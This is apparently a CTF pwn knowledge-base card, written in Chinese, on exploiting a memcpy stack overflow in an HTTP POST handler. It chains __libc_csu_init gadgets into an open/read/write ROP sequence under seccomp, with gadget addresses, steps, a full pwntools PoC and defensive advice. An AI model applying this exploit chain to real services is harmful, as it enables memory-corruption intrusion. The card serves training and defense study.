---
id: ctf-pwn-http-post-memcpy-overflow-csu-gadget-orw
title: HTTP POST memcpy 栈溢出：无 pop rdx 时用 __libc_csu_init 通用 gadget 构造 seccomp 下的 ORW
type: scenario
domain: ctf
path: ctf/pwn
technique: http-post-memcpy-overflow-ret2csu-orw
tags:
- ctf
- pwn
- stack-overflow
- http
- ret2csu
- orw
- seccomp
- rop
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V966
  verified_at: '2026-11-18T09:32:28+08:00'
  notes: 已对照8175原文核对：handle_post 中 memcpy(&dest,...,post_len)，dest 反编译在 rbp-0x528；原文 exp 用 0x528 字节填充接 ROP，gadget_init=0x413A1A(pop rbx/rbp/r12/r13/r14/r15/ret)、gadget_call=0x413A00(mov rdx,r14;mov rsi,r13;mov edi,r12d;call [r15+rbx*8])，依次经 GOT 调 read(0,bss+0x400,0x100)/open(path,0,0)/read(3,..)/write(1,..)，与卡 PoC 逐项一致；已把步骤1中“0x528到saved RIP”改为按反编译 dest=rbp-0x528、原 exp 填充 0x528 后接 ROP、实际 saved RIP 偏移以二进制为准。dedup：与 magic-gadget CSU 写 BSS 卡（add [rbp-0x3d],ebx + fopen/fread/send）及 minihttpd 溢出卡（getflag 内置函数）链路不同，理由成立。未开PIE/沙箱open-read-write与原文一致。CTF题不涉及组件版本。未验证点：PoC未实际运行
url: /docs/ctf/pwn/ctf-pwn-http-post-memcpy-overflow-csu-gadget-orw/
draft: false
kb_aliases:
- __libc_csu_init 通用 gadget 调三参函数
- ret2csu ORW
- HTTP 服务器栈溢出
- seccomp open read write
- 无 pop rdx 的 ROP
---

## 一句话结论

模拟 HTTP 服务器的 POST 处理函数 `lgx::work::work::handle_post` 把 POST body 用 `memcpy` 拷进 `rbp-0x528` 的栈缓冲区且不校验长度，形成栈溢出；程序无 PIE、开了 seccomp（只允许 open/read/write），又没有 `pop rdx` 类 gadget，于是用 `__libc_csu_init` 自带的通用 gadget 连续调用 `read(0, bss, 0x100)`、`open(path,0,0)`、`read(3, bss, 0x100)`、`write(1, bss, 0x100)`，把 flag 打印出来。

## 原理

- **溢出点**：`handle_post` 中 `memcpy(&dest, post_data_ptr, post_len)`，`dest` 位于 `rbp-0x528`，`post_len` 来自请求（Content-Length/实际 body），大于 0x528+8 即可覆盖 saved RBP 与返回地址。
- **为什么需要 csu gadget**：调用 `open`/`read`/`write` 需要同时控制 rdi、rsi、rdx 三个参数，而二进制里没有 `pop rdx; ret`。`__libc_csu_init` 的尾声与循环体提供一对互补 gadget：
  - `0x413A1A`：`add rsp,8; pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret`
  - `0x413A00`：`mov rdx,r14; mov rsi,r13; mov edi,r12d; call qword ptr [r15+rbx*8]; add rbx,1; cmp rbp,rbx; jnz 0x413A00`
  把 `r12` 设为第一个参数、`r13` 第二个、`r14` 第三个、`r15` 设为 GOT 中目标函数地址、`rbx=0`、`rbp=1`，`call [r15]` 后 `rbx` 自增等于 `rbp` 便跳出循环并执行尾声，刚好回到下一个 gadget 的 6 个 pop。
- **为什么用 GOT 指针当函数地址**：无 PIE 时二进制基址固定，`elf.got['read'/'open'/'write']` 直接可写进链；`call [r15+rbx*8]` 解引用即调用对应 libc 函数，不需要泄露 libc。
- **ORW 链**：第一步 `read(0, bss+0x400, 0x100)` 把 `./flag\0` 读进可写段（POST 之后继续向 socket 发送该字符串）；第二步 `open(path,0,0)` 返回 fd=3；第三步 `read(3, buf, 0x100)`；第四步 `write(1, buf, 0x100)` 输出 flag。seccomp 允许这三个 syscall，所以不用 execve。
- **协议交互**：先按 HTTP 格式发 `POST / HTTP/1.1\r\nContent-Length: <len>\r\n\r\n` + 溢出载荷，再直接发送 `./flag\0`，`read(0,...)` 会从同一 TCP 流中读到。

## 触发条件

- 目标服务能接收 POST（HTTP 解析正确、Content-Length 与实际 body 匹配）。
- 二进制无 PIE（或已知基址）、未开栈 Canary；存在 `__libc_csu_init`（老 GCC/glibc 编译）。
- 沙箱只允许 open/read/write 或允许足够 syscall 构造 ORW。

## 利用步骤

1. 逆向 POST 处理链，确认 `memcpy` 目标偏移（反编译显示 `dest` 在 rbp-0x528；原文 exp 用 0x528 字节 `A` 填充后直接接 ROP，实际覆盖 saved RIP 的偏移以目标二进制为准）。
2. 在二进制中定位 `__libc_csu_init` 的 6-pop gadget 与 `mov rdx,r14...call [r15+rbx*8]` gadget。
3. 构造链：`'A'*0x528 + csu_init(rbx=0,rbp=1,r12=0,r13=bss,r14=0x100,r15=GOT.read) + csu_call + (dummy,rbx=0,rbp=1,r12=bss,r13=0,r14=0,r15=GOT.open) + csu_call + ...`。
4. 按 HTTP 发送溢出 body；随后发送 `./flag\0`。
5. 接收 `write(1,...)` 输出的 flag。

## PoC

```python
from pwn import *
context.arch = 'amd64'
elf = ELF('pwn')
csu_init, csu_call = 0x413A1A, 0x413A00
buf = elf.bss() + 0x400

def post(d):
    io.send(b'POST / HTTP/1.1\r\nContent-Length: ' + str(len(d)).encode() + b'\r\n\r\n' + d)

p  = b'A' * 0x528
p += flat([
    csu_init,
    0, 1,                                   # rbx=0, rbp=1
    0, buf, 0x100, elf.got['read'],         # r12=0, r13=buf, r14=0x100, r15=read
    csu_call,
    0, 0, 1, buf, 0, 0, elf.got['open'],    # dummy, rbx=0, rbp=1, r12=buf, r13=0, r14=0, r15=open
    csu_call,
    0, 0, 1, 3, buf, 0x100, elf.got['read'],
    csu_call,
    0, 0, 1, 1, buf, 0x100, elf.got['write'],
    csu_call,
])
post(p)
io.send(b'./flag\x00')
io.interactive()
```

## 变体与关联

- 当代编译器/发行版可能不再生成 `__libc_csu_init`（GCC 15/Ubuntu 26.04 已移除），此时需换 libc 内 gadget 或手动注入，见 [[ctf-pwn-gcc15-ubuntu2604-cet-no-libc-csu-adaptation]]。
- 若沙箱允许 `rt_sigreturn`，可用 SROP 免去三参 gadget，见 [[ctf-pwn-vfs-inode-link-permission-srop-orw]]。
- 若二进制有 `pop rdx; ret` 或可泄露 libc，用 libc gadget 更直接；csu 链的代价是每条调用多 8 字节 dummy 与固定 6 个 pop。
- 变体：`system` 可用但 seccomp 禁 execve 时，统一退化为 ORW（open/read/write 或 openat/sendfile）。

## 检测与防御

- 服务端对 POST body 长度做上限校验，memcpy 使用 `std::min(len, sizeof(dest))` 或以容器（std::string/vector）承载请求体。
- 编译加固：PIE、Canary、FORTIFY_SOURCE、CET/shadow stack，减少可用 gadget。
- 防御方检测：HTTP 请求体异常长大、Content-Length 与 body 不一致、短时间内 POST 后紧接 RAW 字符串（ORW 读路径），以及进程内 seccomp 下出现 open/read/write 连续调用。
